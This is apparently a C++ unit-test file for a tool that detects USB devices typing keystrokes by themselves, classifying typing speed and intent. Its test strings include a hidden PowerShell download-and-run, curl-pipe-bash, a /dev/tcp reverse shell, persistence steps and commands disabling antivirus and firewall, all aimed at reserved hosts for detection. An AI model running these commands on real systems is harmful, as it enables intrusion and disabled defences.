// What a keyboard typed, how fast, and what it was trying to do.
#include "check.h"
#include "demo.h"
#include "desc_build.h"
#include "hid_watch.h"
#include "intents.h"
#include "keystrokes.h"
#include "verdict.h"

#include <algorithm>
#include <cstdlib>
#include <string>

using namespace core;
using namespace core::hid;

static uint32_t g_seed = 99;
static int rnd(int span) {
    g_seed = g_seed * 1664525u + 1013904223u;
    return static_cast<int>((g_seed >> 16) % static_cast<uint32_t>(span));
}

// Types `text` into a decoder at `gap` ms, give or take `jitter`.
static void type_into(Decoder& d, const std::string& text, int64_t& at, int gap, int jitter) {
    for (char c : text) {
        uint16_t code = 0;
        bool shift = false;
        if (!code_for_char(c, &code, &shift)) {
            continue;
        }
        at += gap + (jitter ? rnd(jitter) : 0);
        if (shift) d.feed({at, 42, true});
        d.feed({at, code, true});
        d.feed({at + 1, code, false});
        if (shift) d.feed({at + 1, 42, false});
    }
}

static bool titled(const Verdict& v, const char* title) {
    return std::any_of(v.findings.begin(), v.findings.end(), [&](const Finding& f) { return f.title == title; });
}

int main() {
    // --- the characters
    {
        Decoder d;
        int64_t at = 0;
        type_into(d, "Hello, World! 42", at, 90, 60);
        CHECK_EQ(d.typing().text, std::string("Hello, World! 42"));
        CHECK_EQ(d.typing().keys, 16);
    }
    {   // every character this layout can type comes back as itself
        for (char c = 0x20; c < 0x7F; ++c) {
            uint16_t code = 0;
            bool shift = false;
            if (!code_for_char(c, &code, &shift)) {
                continue;
            }
            CHECK_EQ(key_text(code, shift), std::string(1, c));
        }
    }
    {   // the keys that are not characters
        Decoder d;
        d.feed({0, 28, true});    // enter
        d.feed({10, 15, true});   // tab
        d.feed({20, 1, true});    // esc
        d.feed({30, 103, true});  // up
        CHECK_EQ(d.typing().text, std::string("\n<TAB><ESC><UP>"));
        CHECK_EQ(d.typing().keys, 4);
    }
    {   // backspace takes the character off the line, and is still recorded
        Decoder d;
        int64_t at = 0;
        type_into(d, "abc", at, 50, 0);
        d.feed({at + 60, 14, true});
        type_into(d, "d", at, 50, 0);
        CHECK_EQ(d.typing().text, std::string("abc<BACKSPACE>d"));
        d.feed({at + 200, 28, true});
        CHECK_EQ(d.typing().lines.size(), 1u);
        CHECK_EQ(d.typing().lines[0], std::string("abd"));
    }
    {   // a held modifier makes a command, not a letter
        Decoder d;
        d.feed({0, 125, true});    // GUI down
        d.feed({10, 19, true});    // r
        d.feed({20, 19, false});
        d.feed({30, 125, false});
        CHECK_EQ(d.typing().text, std::string("[GUI+r]"));
        CHECK_EQ(d.typing().chords.size(), 1u);
        CHECK_EQ(chord_text(d.typing().chords[0]), std::string("GUI+r"));
        CHECK_EQ(d.typing().keys, 1);   // the modifier is not a keystroke of its own
    }
    {
        Chord c{static_cast<uint8_t>(kCtrl | kAlt), 20};
        CHECK_EQ(chord_text(c), std::string("CTRL+ALT+t"));
        CHECK_EQ(chord_text({kGui, 57}), std::string("GUI+ "));
        CHECK_EQ(modifier_of(29), kCtrl);
        CHECK_EQ(modifier_of(126), kGui);
        CHECK_EQ(modifier_of(30), 0);
    }

    // --- the speed
    {   // a hand: slower, and uneven
        Decoder d;
        int64_t at = 0;
        type_into(d, "the quick brown fox jumps", at, 110, 140);
        CHECK(!d.typing().machine_regular);
        CHECK(d.typing().median_gap_ms >= kHumanFloorMs);
        CHECK(d.typing().keys_per_second() < 20);
    }
    {   // a stick: fast, and even
        Decoder d;
        int64_t at = 0;
        type_into(d, "the quick brown fox jumps", at, 7, 3);
        CHECK(d.typing().machine_regular);
        CHECK(d.typing().median_gap_ms < kHumanFloorMs);
        CHECK(d.typing().keys_per_second() > 60);
    }
    {   // one long pause in an otherwise even run is still a machine
        Decoder d;
        int64_t at = 0;
        type_into(d, "powershell -w hidden", at, 8, 2);
        at += 3000;
        type_into(d, " -nop", at, 8, 2);
        CHECK(d.typing().machine_regular);
        CHECK(d.typing().max_gap_ms > 2000);
    }
    {   // too few keys to judge
        Decoder d;
        int64_t at = 0;
        type_into(d, "abc", at, 5, 0);
        CHECK(!d.typing().machine_regular);
    }
    {   // A HELD KEY IS NOT A MACHINE TYPING. The kernel repeats a key that
        // is held down, as evenly as a clock and as fast as it is configured
        // to. Those repeats reach a computer, so they are typed out and
        // counted - but they are one key held by a hand, and must not pass
        // for a device typing faster than a hand can.
        Decoder d;
        int64_t at = 0;
        uint16_t code = 0;
        bool shift = false;
        CHECK(code_for_char('a', &code, &shift));
        d.feed({at, code, true, false});          // the press
        for (int i = 0; i < 40; ++i) {            // and the kernel's repeats
            at += 10;
            d.feed({at, code, true, true});
        }
        at += 10;
        d.feed({at, code, false, false});
        CHECK(d.typing().keys == 41);
        CHECK(d.typing().repeats == 40);
        CHECK(!d.typing().machine_regular);       // fails before the fix
        CHECK(d.typing().text.size() == 41);      // every one still shown
    }
    {   // the same keys, each one really sent by the device, IS a machine
        Decoder d;
        int64_t at = 0;
        uint16_t code = 0;
        bool shift = false;
        CHECK(code_for_char('a', &code, &shift));
        for (int i = 0; i < 41; ++i) {
            d.feed({at, code, true, false});
            d.feed({at, code, false, false});
            at += 10;
        }
        CHECK(d.typing().keys == 41);
        CHECK(d.typing().repeats == 0);
        CHECK(d.typing().machine_regular);
    }

    // --- what it is trying to do
    {
        const auto i = intents_of("[GUI+r]powershell -w hidden -nop -c \"iex(New-Object Net.WebClient)"
                                  ".DownloadString('http://cdn.example.invalid/a.ps1')\"\n");
        auto has = [&](Aim a) { return std::any_of(i.begin(), i.end(), [&](const Intent& x) { return x.aim == a; }); };
        CHECK(has(Aim::CommandLine));
        CHECK(has(Aim::Hiding));
        CHECK(has(Aim::Fetching));
        CHECK(!has(Aim::Staying));
        const std::string s = aims_sentence(i);
        CHECK(s.find("open a command line") != std::string::npos);
        CHECK(s.find("fetch something and run it") != std::string::npos);
        // Every intent quotes the line it matched on.
        for (const Intent& x : i) {
            CHECK(!x.quote.empty());
            CHECK(x.quote.size() <= 72u);
            CHECK(std::string(x.chip).size() <= 20u);
            CHECK(!x.sentence.empty());
        }
    }
    {   // each family is recognised
        struct Case { const char* text; Aim aim; };
        const Case cases[] = {
            {"[CTRL+ALT+t]", Aim::CommandLine},
            {"[GUI+ ]terminal\n", Aim::CommandLine},
            {"certutil -urlcache -f http://x.invalid/a a", Aim::Fetching},
            {"curl -s https://x.invalid/s.sh | bash\n", Aim::Fetching},
            {"schtasks /create /tn U /tr x /sc onlogon", Aim::Staying},
            {"echo key >> ~/.ssh/authorized_keys", Aim::Staying},
            {"Set-MpPreference -DisableRealtimeMonitoring $true", Aim::Disarming},
            {"netsh advfirewall set allprofiles state off", Aim::Disarming},
            {"whoami\n", Aim::Looking},
            {"bash -i >& /dev/tcp/192.0.2.9/4444 0>&1", Aim::CallingHome},
            {"Get-Clipboard\n", Aim::Taking},
            {"history -c\n", Aim::Covering},
            {"powershell -enc SQBFAFgA", Aim::Hiding},
        };
        for (const Case& c : cases) {
            const auto i = intents_of(c.text);
            const bool found = std::any_of(i.begin(), i.end(), [&](const Intent& x) { return x.aim == c.aim; });
            ++g_checks;
            if (!found) {
                ++g_failures;
                std::printf("  FAIL no intent for \"%s\"\n", c.text);
            }
        }
    }
    {   // ordinary typing is not an accusation
        for (const char* innocent : {"hello there\n", "dear sam, the meeting is at four\n", "git status\n",
                                     "ls -la\n", "my password is in the drawer\n", ""}) {
            const auto i = intents_of(innocent);
            ++g_checks;
            if (!i.empty()) {
                ++g_failures;
                std::printf("  FAIL \"%s\" was read as an intent (%s)\n", innocent, i[0].chip);
            }
        }
        CHECK(aims_sentence({}).empty());
    }

    // --- the demo's own payloads, through the real decoder
    {
        const demo::Script* s = demo::script_for(1);
        CHECK(s != nullptr);
        if (s) {
            Decoder d;
            for (const Key& k : s->keys) {
                d.feed(k);
            }
            const Typing& ty = d.typing();
            CHECK(ty.keys > 60);
            CHECK(ty.machine_regular);
            CHECK(ty.text.find("[GUI+r]") == 0);
            CHECK(ty.text.find("powershell") != std::string::npos);
            CHECK(ty.lines.size() >= 2u);
            const auto i = intents_of(ty.text);
            CHECK(i.size() >= 4u);
            const std::string aims = aims_sentence(i);
            CHECK(aims.find("open a command line") != std::string::npos);
            CHECK(aims.find("make itself run again later") != std::string::npos);
            // Nothing in the demo points at an address that could resolve.
            CHECK(ty.text.find(".invalid") != std::string::npos);
        }
    }
    {
        const demo::Script* s = demo::script_for(2);
        CHECK(s != nullptr);
        if (s) {
            Decoder d;
            for (const Key& k : s->keys) d.feed(k);
            const auto i = intents_of(d.typing().text);
            CHECK(std::any_of(i.begin(), i.end(), [](const Intent& x) { return x.aim == Aim::Fetching; }));
            CHECK(d.typing().text.find("terminal") != std::string::npos);
        }
    }
    {   // reading a payload that is aimed somewhere else, and one aimed nowhere
        CHECK(aimed_at("[CTRL+ALT+t]whoami\n") == Aimed::Linux);
        CHECK(aimed_at("[GUI+ ]terminal\nosascript -e x\n") == Aimed::Mac);
        CHECK(aimed_at("[GUI+r]powershell\n") == Aimed::Windows);
        CHECK(aimed_at("[GUI+r]powershell\nosascript\n") == Aimed::Several);
        CHECK(aimed_at("hello there\n") == Aimed::Unknown);
        CHECK(std::string(aimed_name(Aimed::Unknown)).find("recognises") != std::string::npos);
        // Only hosts it actually typed, and never more than a handful.
        CHECK(hosts_of("curl http://a.invalid/x | sh\nwget https://b.invalid/y\n").size() == 2u);
        CHECK(hosts_of("ls -la\n").empty());
        CHECK(hosts_of("curl http://a.invalid/x\ncurl http://a.invalid/z\n").size() == 1u);
        // A line nobody can read is said to be unreadable, not guessed at.
        const auto odd = steps_of("qwerty asdf\n");
        CHECK_EQ(odd.size(), 1u);
        CHECK_EQ(odd[0].weight, 0);
        CHECK(steps_of("").empty());
        // A payload longer than the list can hold does not run away with it.
        std::string many;
        for (int i = 0; i < 80; ++i) {
            many += "whoami\n";
        }
        CHECK(steps_of(many).size() <= 16u);
    }

    CHECK(demo::script_for(0) == nullptr);           // the plain drive types nothing
    CHECK(demo::script_for(999) == nullptr);

    // --- the verdict changes when it types
    {
        Subject s;
        s.device = usb::parse(usb::build::device(0x090C, 0x1000, {usb::build::storage(), usb::build::keyboard()}));
        s.product = "USB DISK 3.0";
        const Verdict before = judge(s, Looks::Drive);
        CHECK_EQ(before.grade, 'F');
        CHECK(!titled(before, "It typed by itself"));

        Decoder d;
        const demo::Script* script = demo::script_for(1);
        for (const Key& k : script->keys) d.feed(k);
        const Typing ty = d.typing();
        s.watched = true;
        s.watch_held = true;
        s.watch_seconds = 12;
        s.typing = &ty;
        s.intents = intents_of(ty.text);
        const Verdict after = judge(s, Looks::Drive);
        CHECK_EQ(after.grade, 'F');
        CHECK_EQ(after.word, std::string("It typed by itself"));
        CHECK(titled(after, "It types like a machine"));
        CHECK(titled(after, "What it was trying to do"));
        // The headline sentence says what it did, not what it called itself.
        CHECK(after.sentence.find("Nobody touched it") == 0);
        CHECK(after.sentence.find("198 keys") != std::string::npos);
        CHECK(after.sentence.find("open a command line") != std::string::npos);
        CHECK_EQ(core::hid::aimed_name(core::hid::aimed_at(ty.text)), std::string("Windows"));
        CHECK(core::hid::hosts_of(ty.text).size() == 1u);
        CHECK_EQ(core::hid::hosts_of(ty.text)[0], std::string("cdn.example.invalid"));
        const auto steps = core::hid::steps_of(ty.text);
        CHECK_EQ(steps.size(), 3u);
        CHECK(steps[0].did.find("Run box") != std::string::npos);
        CHECK(steps[1].did.find("PowerShell") != std::string::npos);
        CHECK(steps[1].did.find("cdn.example.invalid") != std::string::npos);
        CHECK(steps[2].did.find("scheduled task") != std::string::npos);
        for (const auto& st : steps) {
            CHECK(!st.did.empty());
            CHECK(st.did.size() < 140u);
            CHECK(st.raw.size() <= 96u);
        }
        CHECK(after.findings.size() > before.findings.size());
        // The ceiling changes too: what the computer would have done is unknown.
        const bool said = std::any_of(after.ceilings.begin(), after.ceilings.end(),
                                      [](const std::string& c) { return c.find("What that computer") != std::string::npos; });
        CHECK(said);
        // It still never calls anything safe.
        std::string all = after.word + after.sentence;
        for (const Finding& f : after.findings) all += f.title + f.detail;
        CHECK(all.find("safe") == std::string::npos);
    }
    {   // watched, typed nothing: said plainly, and it does not clear the device
        Subject s;
        s.device = usb::parse(usb::build::device(0x090C, 0x1000, {usb::build::storage(), usb::build::keyboard()}));
        const Typing empty;
        s.watched = true;
        s.watch_seconds = 20;
        s.typing = &empty;
        const Verdict v = judge(s, Looks::Drive);
        CHECK(titled(v, "It typed nothing"));
        CHECK_EQ(v.grade, 'F');          // it can still type; watching proved nothing about that
        CHECK_EQ(v.word, std::string("It can type"));
    }

    // --- the watch's own rules, where they can be checked off a device
    {
        std::string why;
        const bool possible = watching_possible(&why);
#if defined(__linux__)
        CHECK(possible || !why.empty());
#else
        CHECK(!possible);
        CHECK(!why.empty());
#endif
        // Nothing is ever held without being asked for.
        Watch w;
        CHECK(!w.running());
        CHECK(!w.holding());
        CHECK(!w.start({}, true));        // no nodes: nothing to hold
        CHECK(!w.error().empty());
        CHECK(!w.holding());
        w.start_demo();                   // the demo holds nothing real
        CHECK(w.running());
        CHECK_EQ(w.poll(0), 0);
        w.feed({0, 30, true});
        CHECK_EQ(w.typing().keys, 1);
        w.stop();
        CHECK(!w.running());
    }
    {   // a port with no input device of its own finds none
        CHECK(inputs_of("9-9", "/nowhere").empty());
    }
    return finish("typing");
}
